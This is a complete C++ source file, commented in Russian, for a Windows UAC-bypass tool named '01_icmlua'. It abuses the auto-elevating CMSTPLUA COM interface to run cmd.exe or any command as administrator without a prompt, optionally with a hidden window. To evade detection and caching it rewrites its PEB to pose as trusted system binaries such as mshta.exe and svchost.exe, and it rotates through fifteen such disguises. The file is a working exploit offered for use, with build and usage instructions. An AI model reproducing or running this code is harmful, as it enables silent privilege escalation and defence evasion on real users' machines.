// 01_icmlua — тихое повышение через CMSTPLUA (ICMLuaUtil)
//
// Работает для split-token администратора. Окно UAC не показывается.
//
// Ключевые детали (проверено на Win11 22631.5909):
//   CLSID {3E5FC7F9-9A51-4367-9063-A120244FBEC7}  CMSTPLUA, Elevation\Enabled=1
//   IID   {6EDD6D74-C007-4E75-B76A-E5740995E24C}  ICMLuaUtil
//   ShellExec — 9-й слот vtable (не 4-й, как во многих статьях)
//   Перед CoGetObject нужна PEB-маска: AppInfo сверяет имя клиентского процесса
//
// ПОЧЕМУ ПЕРЕСТАЁТ РАБОТАТЬ И КАК ЭТО ЛЕЧИТСЯ:
//   AppInfo кэширует разрешение на тихое повышение в паре
//   (имя образа из PEB, CLSID) внутри сессии входа. Первая активация
//   проходит, последующие с той же маской получают 0x800704C7
//   (ERROR_CANCELLED) до перезагрузки/выхода из системы.
//   Смена маски на другое доверенное имя снова даёт S_OK, поэтому здесь
//   маски ротируются: каждый запуск берёт следующее имя из списка,
//   индекс сохраняется в %LOCALAPPDATA%\uacbypass\mask.idx.
//   Это позволяет подниматься много раз подряд в одной сессии.
//
// Сборка: build.cmd  (MSVC x64)
// Использование:
//   icmlua.exe                             -> cmd.exe от админа
//   icmlua.exe "whoami /groups"            -> произвольная команда
//   icmlua.exe --mask mshta.exe "cmd"      -> конкретная маска
//   icmlua.exe --mask reset                -> сбросить ротацию
//   icmlua.exe --list-masks                -> показать список масок

#define _WIN32_WINNT 0x0A00
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <objbase.h>
#include <io.h>
#include <fcntl.h>
#include <cstdio>
#include <string>
#include <vector>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")

// ---------------------------------------------------------------------------
// Маски: доверенные подписанные бинарники Microsoft, имя которых AppInfo
// считает безопасным для auto-elevate. Порядок = порядок ротации.
// ---------------------------------------------------------------------------
static const wchar_t *kMasks[] = {
    L"C:\\Windows\\System32\\rundll32.exe",
    L"C:\\Windows\\System32\\mshta.exe",
    L"C:\\Windows\\System32\\dllhost.exe",
    L"C:\\Windows\\System32\\svchost.exe",
    L"C:\\Windows\\System32\\mmc.exe",
    L"C:\\Windows\\System32\\wusa.exe",
    L"C:\\Windows\\explorer.exe",
    L"C:\\Windows\\System32\\WerFault.exe",
    L"C:\\Windows\\System32\\msinfo32.exe",
    L"C:\\Windows\\System32\\computerdefaults.exe",
    L"C:\\Windows\\System32\\fodhelper.exe",
    L"C:\\Windows\\System32\\sdclt.exe",
    L"C:\\Windows\\System32\\cmstp.exe",
    L"C:\\Windows\\System32\\wscript.exe",
    L"C:\\Windows\\System32\\cscript.exe",
};
static const int kMaskCount = static_cast<int>(sizeof(kMasks) / sizeof(kMasks[0]));

static const GUID CLSID_CMSTPLUA =
{ 0x3E5FC7F9, 0x9A51, 0x4367, { 0x90, 0x63, 0xA1, 0x20, 0x24, 0x4F, 0xBE, 0xC7 } };
static const GUID IID_ICMLuaUtil =
{ 0x6EDD6D74, 0xC007, 0x4E75, { 0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C } };

struct ICMLuaUtilVtbl
{
    HRESULT(STDMETHODCALLTYPE *QueryInterface)(void *, REFIID, void **);
    ULONG(STDMETHODCALLTYPE *AddRef)(void *);
    ULONG(STDMETHODCALLTYPE *Release)(void *);
    HRESULT(STDMETHODCALLTYPE *SetRasCredentials)(void *);
    HRESULT(STDMETHODCALLTYPE *SetRasEntryProperties)(void *);
    HRESULT(STDMETHODCALLTYPE *DeleteRasEntry)(void *);
    HRESULT(STDMETHODCALLTYPE *LaunchInfSection)(void *);
    HRESULT(STDMETHODCALLTYPE *LaunchInfSectionEx)(void *);
    HRESULT(STDMETHODCALLTYPE *CreateLayerDirectory)(void *);
    HRESULT(STDMETHODCALLTYPE *ShellExec)(void *, LPCWSTR, LPCWSTR, LPCWSTR, ULONG, ULONG);
    HRESULT(STDMETHODCALLTYPE *SetRegistryStringValue)(void *, HKEY, LPCWSTR, LPCWSTR, LPCWSTR);
    HRESULT(STDMETHODCALLTYPE *DeleteRegistryStringValue)(void *, HKEY, LPCWSTR, LPCWSTR);
    HRESULT(STDMETHODCALLTYPE *DeleteRegKeysWithoutSubKeys)(void *);
    HRESULT(STDMETHODCALLTYPE *DeleteRegTree)(void *);
};

struct ICMLuaUtil { const ICMLuaUtilVtbl *lpVtbl; };

// ---------------------------------------------------------------------------
// PEB
// ---------------------------------------------------------------------------
typedef struct _MY_US { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } MY_US;
typedef struct _MY_PP
{
    BYTE r1[16];
    PVOID r2[10];
    MY_US ImagePathName;
    MY_US CommandLine;
} MY_PP;
typedef struct _MY_PEB
{
    BYTE r1[2];
    BYTE BeingDebugged;
    BYTE r2[1];
    PVOID r3[2];
    PVOID Ldr;
    MY_PP *ProcessParameters;
} MY_PEB;

static bool masquerade(const std::wstring &fake)
{
#ifdef _WIN64
    MY_PEB *peb = reinterpret_cast<MY_PEB *>(__readgsqword(0x60));
#else
    MY_PEB *peb = reinterpret_cast<MY_PEB *>(__readfsdword(0x30));
#endif
    if (!peb || !peb->ProcessParameters) return false;
    MY_PP *pp = peb->ProcessParameters;
    size_t n = fake.size();
    size_t bytes = (n + 1) * sizeof(wchar_t);

    bool ok = true;
    auto set = [&](MY_US &us)
    {
        if (!us.Buffer || us.MaximumLength < bytes) { ok = false; return; }
        wmemcpy(us.Buffer, fake.c_str(), n);
        us.Buffer[n] = 0;
        us.Length = static_cast<USHORT>(n * sizeof(wchar_t));
    };
    set(pp->ImagePathName);
    set(pp->CommandLine);
    return ok;
}

// ---------------------------------------------------------------------------
// Состояние ротации масок
// ---------------------------------------------------------------------------
static std::wstring stateDir()
{
    wchar_t buf[MAX_PATH] = { 0 };
    DWORD n = GetEnvironmentVariableW(L"LOCALAPPDATA", buf, MAX_PATH);
    std::wstring d = (n > 0 && n < MAX_PATH) ? buf : L"C:\\ProgramData";
    d += L"\\uacbypass";
    CreateDirectoryW(d.c_str(), nullptr);
    return d;
}

static int readMaskIndex()
{
    std::wstring p = stateDir() + L"\\mask.idx";
    HANDLE h = CreateFileW(p.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return 0;
    char b[32] = { 0 };
    DWORD got = 0;
    ReadFile(h, b, sizeof(b) - 1, &got, nullptr);
    CloseHandle(h);
    int v = atoi(b);
    if (v < 0 || v >= kMaskCount) v = 0;
    return v;
}

static void writeMaskIndex(int v)
{
    std::wstring p = stateDir() + L"\\mask.idx";
    HANDLE h = CreateFileW(p.c_str(), GENERIC_WRITE, 0, nullptr,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;
    char b[32];
    int n = sprintf_s(b, "%d", v);
    DWORD w = 0;
    WriteFile(h, b, n, &w, nullptr);
    CloseHandle(h);
}

// ---------------------------------------------------------------------------
static bool findCmstpluaClsid(GUID &out)
{
    const wchar_t *roots[] = {
        L"Software\\Classes\\CLSID",
        L"Software\\Classes\\WOW6432Node\\CLSID",
    };
    for (int ri = 0; ri < 2; ++ri)
    {
        HKEY hk = nullptr;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, roots[ri], 0, KEY_READ, &hk) != ERROR_SUCCESS)
            continue;
        DWORD idx = 0;
        wchar_t name[128];
        for (;;)
        {
            DWORD nlen = 128;
            if (RegEnumKeyExW(hk, idx++, name, &nlen, nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS)
                break;
            wchar_t sub[320], ips[512];
            swprintf_s(sub, L"%s\\%s\\InProcServer32", roots[ri], name);
            HKEY hIps = nullptr;
            if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, sub, 0, KEY_READ, &hIps) != ERROR_SUCCESS)
                continue;
            DWORD sz = sizeof(ips), typ = 0;
            bool isCmstplua = RegQueryValueExW(hIps, L"", nullptr, &typ,
                                               (LPBYTE)ips, &sz) == ERROR_SUCCESS &&
                              typ == REG_EXPAND_SZ &&
                              _wcsicmp(ips, L"%SystemRoot%\\System32\\cmstplua.dll") == 0;
            bool elev = false;
            if (isCmstplua)
            {
                wchar_t ev[384];
                swprintf_s(ev, L"%s\\%s\\Elevation", roots[ri], name);
                HKEY hEv = nullptr;
                DWORD enabled = 0, esz = sizeof(enabled);
                elev = RegOpenKeyExW(HKEY_LOCAL_MACHINE, ev, 0, KEY_READ, &hEv) == ERROR_SUCCESS &&
                       RegQueryValueExW(hEv, L"Enabled", nullptr, nullptr,
                                        (LPBYTE)&enabled, &esz) == ERROR_SUCCESS &&
                       enabled == 1;
                if (hEv) RegCloseKey(hEv);
            }
            if (hIps) RegCloseKey(hIps);
            if (elev)
            {
                std::wstring g = name;
                if (g.size() >= 38 && g[0] == L'{' && g[37] == L'}')
                {
                    if (CLSIDFromString(g.c_str(), &out) == S_OK)
                    {
                        RegCloseKey(hk);
                        return true;
                    }
                }
            }
        }
        RegCloseKey(hk);
    }
    return false;
}

static bool tokenIsElevated(DWORD pid)
{
    HANDLE hp = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!hp) return false;
    HANDLE ht = nullptr;
    bool high = false;
    if (OpenProcessToken(hp, TOKEN_QUERY, &ht))
    {
        TOKEN_ELEVATION e{};
        DWORD sz = sizeof(e);
        high = GetTokenInformation(ht, TokenElevation, &e, sz, &sz) && e.TokenIsElevated;
        CloseHandle(ht);
    }
    CloseHandle(hp);
    return high;
}

// ---------------------------------------------------------------------------
// Одна попытка активации с заданной маской
// ---------------------------------------------------------------------------
static HRESULT activateAndExec(const std::wstring &mask, const std::wstring &payload,
                               const std::wstring &exe, DWORD show)
{
    if (!masquerade(mask)) return E_FAIL;

    GUID clsid{};
    if (!findCmstpluaClsid(clsid))
        clsid = CLSID_CMSTPLUA;

    wchar_t mon[192];
    swprintf_s(mon, L"Elevation:Administrator!new:{%08lX-%04hX-%04hX-%02X%02X-%02X%02X%02X%02X%02X%02X}",
               clsid.Data1, clsid.Data2, clsid.Data3,
               clsid.Data4[0], clsid.Data4[1], clsid.Data4[2], clsid.Data4[3],
               clsid.Data4[4], clsid.Data4[5], clsid.Data4[6], clsid.Data4[7]);

    BIND_OPTS3 bo{};
    bo.cbStruct = sizeof(bo);
    bo.dwClassContext = CLSCTX_LOCAL_SERVER;

    ICMLuaUtil *p = nullptr;
    HRESULT hr = CoGetObject(mon, &bo, IID_ICMLuaUtil, reinterpret_cast<void **>(&p));
    if (FAILED(hr) || !p) return hr ? hr : E_FAIL;

    hr = p->lpVtbl->ShellExec(p, exe.c_str(), payload.empty() ? nullptr : payload.c_str(),
                              L"C:\\Windows\\System32", SEE_MASK_DEFAULT, show);
    p->lpVtbl->Release(p);
    return hr;
}

// ---------------------------------------------------------------------------
static void usage()
{
    wprintf(L"01_icmlua — тихое повышение через CMSTPLUA\n\n");
    wprintf(L"  icmlua.exe [--mask <имя|путь>] [--hide] [команда]\n\n");
    wprintf(L"  Без аргументов поднимает cmd.exe.\n");
    wprintf(L"  --mask mshta.exe   конкретная маска (имя из System32 или полный путь)\n");
    wprintf(L"  --mask reset       сбросить ротацию масок\n");
    wprintf(L"  --list-masks       показать список масок\n");
    wprintf(L"  --hide             запустить без окна консоли\n\n");
    wprintf(L"Пример:\n");
    wprintf(L"  icmlua.exe \"whoami /groups\"\n");
    wprintf(L"  icmlua.exe --mask mshta.exe \"cmd.exe /c echo test\"\n");
}

static std::wstring resolveMask(const std::wstring &arg)
{
    if (arg.find(L'\\') != std::wstring::npos) return arg;
    return L"C:\\Windows\\System32\\" + arg;
}

int wmain(int argc, wchar_t **argv)
{
    SetConsoleOutputCP(CP_UTF8);
    _setmode(_fileno(stdout), _O_U8TEXT);
    bool show = true;
    int forcedMask = -1;                 // >=0 — индекс из списка
    std::wstring customMask;             // задана маска вне списка
    std::wstring payload;
    bool gotCmd = false;

    for (int i = 1; i < argc; ++i)
    {
        std::wstring a = argv[i];
        if (a == L"--list-masks")
        {
            for (int k = 0; k < kMaskCount; ++k) wprintf(L"  %d  %ls\n", k, kMasks[k]);
            return 0;
        }
        if (a == L"--mask")
        {
            if (i + 1 >= argc) { wprintf(L"[-] --mask требует значение\n"); return 2; }
            std::wstring v = argv[++i];
            if (v == L"reset")
            {
                writeMaskIndex(0);
                wprintf(L"[*] ротация масок сброшена\n");
                return 0;
            }
            std::wstring full = resolveMask(v);
            forcedMask = -1;
            customMask.clear();
            for (int k = 0; k < kMaskCount; ++k)
                if (_wcsicmp(full.c_str(), kMasks[k]) == 0) { forcedMask = k; break; }
            if (forcedMask < 0) customMask = full;   // вне списка — без ротации
            continue;
        }
        if (a == L"--hide") { show = false; continue; }
        if (a == L"--help" || a == L"-h" || a == L"/?") { usage(); return 0; }

        if (gotCmd) payload += L' ';
        payload += a;
        gotCmd = true;
    }

    const std::wstring exe = L"C:\\Windows\\System32\\cmd.exe";
    const DWORD showFlag = show ? SW_SHOW : SW_HIDE;

    HRESULT hrInit = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    if (FAILED(hrInit) && hrInit != RPC_E_CHANGED_MODE)
    {
        wprintf(L"[-] CoInitializeEx 0x%08lX\n", hrInit);
        return 1;
    }

    bool ok = false;

    if (!customMask.empty())
    {
        // Явно заданная маска: одна попытка, без ротации.
        wprintf(L"[*] маска: %ls\n", customMask.c_str());
        HRESULT hr = activateAndExec(customMask, payload, exe, showFlag);
        wprintf(L"    результат: 0x%08lX\n", hr);
        ok = SUCCEEDED(hr);
    }
    else if (forcedMask >= 0)
    {
        wprintf(L"[*] маска: %ls\n", kMasks[forcedMask]);
        HRESULT hr = activateAndExec(kMasks[forcedMask], payload, exe, showFlag);
        wprintf(L"    результат: 0x%08lX\n", hr);
        ok = SUCCEEDED(hr);
    }
    else
    {
        // Ротация: стартуем с сохранённого индекса и идём по кругу.
        const int start = readMaskIndex();
        for (int t = 0; t < kMaskCount; ++t)
        {
            const int idx = (start + t) % kMaskCount;
            const wchar_t *mask = kMasks[idx];
            wprintf(L"[*] маска %d/%d: %ls\n", idx, kMaskCount, mask);

            HRESULT hr = activateAndExec(mask, payload, exe, showFlag);
            wprintf(L"    результат: 0x%08lX\n", hr);

            if (SUCCEEDED(hr))
            {
                writeMaskIndex((idx + 1) % kMaskCount);
                ok = true;
                break;
            }
            // 0x800704C7 (ERROR_CANCELLED) = эта маска в сессии «сожжена»;
            // пробуем следующую.
        }
    }

    if (hrInit == S_OK) CoUninitialize();

    if (ok)
    {
        wprintf(L"[+] OK\n");
        return 0;
    }
    wprintf(L"[-] не удалось: все доступные маски в этой сессии отработаны.\n");
    wprintf(L"    Нужен выход/вход в систему (или перезагрузка).\n");
    return 1;
}
